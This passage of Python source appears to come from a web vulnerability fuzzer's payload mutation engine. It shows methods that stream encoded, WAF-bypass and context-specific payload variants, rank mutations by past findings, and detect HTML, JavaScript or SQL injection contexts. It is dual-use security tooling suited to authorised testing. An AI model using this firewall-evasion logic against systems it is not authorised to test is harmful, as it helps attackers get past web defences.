        waf_vendor: Optional[str] = None
    ) -> Iterator[str]:
        """Generate next level mutations as a stream."""
        # Apply encoding techniques
        for encoding in self.encoding_techniques:
            encoded = self._apply_encoding(mutation, encoding, context)
            if encoded and encoded not in self.generated_mutations:
                yield encoded
        
        # Apply WAF bypass techniques (vendor-priority ordered)
        for bypass in self._ordered_waf_techniques(waf_vendor):
            bypassed = self._apply_waf_bypass(mutation, bypass, context)
            if bypassed and bypassed not in self.generated_mutations:
                yield bypassed

        # Apply context-specific mutations
        if context in self.context_strategies:
            for strategy in self.context_strategies[context]:
                context_mut = self._apply_context_mutation(mutation, strategy, context)
                if context_mut and context_mut not in self.generated_mutations:
                    yield context_mut
        
        # Apply noise injection
        if self.noise_injection:
            noisy = self._inject_noise(mutation, context)
            if noisy and noisy not in self.generated_mutations:
                yield noisy
        
        # Combinatorial combinations
        if self.diversity == "high":
            for combined in self._combinatorial_combine(mutation, context):
                if combined not in self.generated_mutations:
                    yield combined
        
        # Nested encoding
        if iteration < 5:
            for nested in self._apply_nested_encoding(mutation, context, depth=2):
                if nested not in self.generated_mutations:
                    yield nested
    
    def _ml_prioritize_mutations(self, mutations: List[str]) -> List[str]:
        """
        ML-based mutation prioritization using response patterns.
        
        Args:
            mutations: List of mutations to prioritize
            
        Returns:
            Prioritized list of mutations
        """
        if not self.mutation_scores:
            return mutations
        
        # Score mutations based on multiple factors
        scored = []
        for mut in mutations:
            score = self.mutation_scores.get(mut, 0.0)
            
            # Boost score if mutation led to findings
            if mut in self.finding_mutations:
                score += 1.0
            
            # Boost score based on effectiveness
            effectiveness = self.effectiveness_scores.get(mut, 0.0)
            score += effectiveness * 0.5
            
            # Boost score if similar mutations were successful
            for tracked_mut, tracked_score in self.mutation_scores.items():
                if tracked_mut != mut and self._mutation_similarity(mut, tracked_mut) > 0.7:
                    score += tracked_score * 0.3
            
            scored.append((mut, score))
        
        # Sort by score and return top mutations
        scored.sort(key=lambda x: x[1], reverse=True)
        return [m for m, _ in scored[:max(1, len(mutations) // 2)]]
    
    def _mutation_similarity(self, mut1: str, mut2: str) -> float:
        """Calculate similarity between two mutations."""
        if not mut1 or not mut2:
            return 0.0
        
        # Simple similarity based on common characters
        set1 = set(mut1)
        set2 = set(mut2)
        intersection = len(set1 & set2)
        union = len(set1 | set2)
        
        return intersection / union if union > 0 else 0.0
    
    def _advanced_context_detection(self, payload: str) -> str:
        """
        Enhanced context detection with pattern matching.
        
        Args:
            payload: Payload to analyze
            
        Returns:
            Detected context
        """
        payload_lower = payload.lower()
        
        # Multi-context detection (hybrid contexts)
        html_indicators = ["<script", "</script>", "<img", "<svg", "<div", "<span"]
        js_indicators = ["alert(", "eval(", "function", "setTimeout", "setInterval"]
        sql_indicators = ["select", "union", "insert", "update", "delete", "drop"]
        
        html_count = sum(1 for ind in html_indicators if ind in payload_lower)
        js_count = sum(1 for ind in js_indicators if ind in payload_lower)
        sql_count = sum(1 for ind in sql_indicators if ind in payload_lower)
        
        # Hybrid context detection
        if html_count > 0 and js_count > 0:
            return "html-js-hybrid"
        elif html_count > 0 and sql_count > 0:
            return "html-sql-hybrid"
        elif js_count > 0 and sql_count > 0:
            return "js-sql-hybrid"
        
        # Single context detection (fallback to original)
        return self._detect_context(payload)
    
    def _adaptive_mutation_depth(self, current_depth: int, success_rate: float) -> int:
        """
        Dynamically adjust mutation depth based on success rate.
        
        Args:
            current_depth: Current mutation depth
            success_rate: Success rate of mutations (0.0 to 1.0)
            
        Returns:
            Adjusted depth
        """
        if not self.adaptive_depth:
            return current_depth
        
        # Increase depth if success rate is high
        if success_rate > 0.3:
            return min(current_depth + 2, 999999)
        # Decrease depth if success rate is very low
        elif success_rate < 0.05:
            return max(current_depth - 1, 1)
        
        return current_depth
    
    def _mutation_effectiveness_analysis(self, mutation: str, found_vulnerability: bool) -> None:
        """
        Track and learn from successful mutations.
        
        Args:
            mutation: The mutation that was tested
            found_vulnerability: Whether this mutation found a vulnerability
        """
        if not self.effectiveness_tracking:
            return
        
        if found_vulnerability:
            self.finding_mutations.add(mutation)
            self.effectiveness_scores[mutation] = min(
                self.effectiveness_scores.get(mutation, 0.0) + 0.5,
                10.0
            )
        else:
            # Slight decrease for unsuccessful mutations
            current_score = self.effectiveness_scores.get(mutation, 0.0)
            self.effectiveness_scores[mutation] = max(current_score - 0.1, 0.0)
    
    def _get_cached_mutation(self, key: str) -> Optional[str]:
        """Get mutation from LRU cache."""
        if not self.mutation_caching or self.memory_optimization != "lru":
            return None
        
        if key in self.mutation_cache:
            # Move to end (most recently used)
            self.mutation_cache.move_to_end(key)
            return self.mutation_cache[key]
        return None
    
    def _cache_mutation(self, key: str, mutation: str) -> None:
        """Cache mutation in LRU cache."""
        if not self.mutation_caching or self.memory_optimization != "lru":
            return
        
        if key in self.mutation_cache:
            self.mutation_cache.move_to_end(key)
        else:
            self.mutation_cache[key] = mutation
            # LRU eviction: remove oldest entries if cache exceeds size limit
            while len(self.mutation_cache) > self.cache_size:
                self.mutation_cache.popitem(last=False)
    
    def reset(self) -> None:
        """Reset mutation tracking."""
        self.generated_mutations.clear()
        self.mutation_tree.clear()
        self.mutation_scores.clear()
        self.success_tracking.clear()
        self.response_history.clear()
        self.effectiveness_scores.clear()
        self.finding_mutations.clear()
        if hasattr(self, 'mutation_cache'):
            self.mutation_cache.clear()
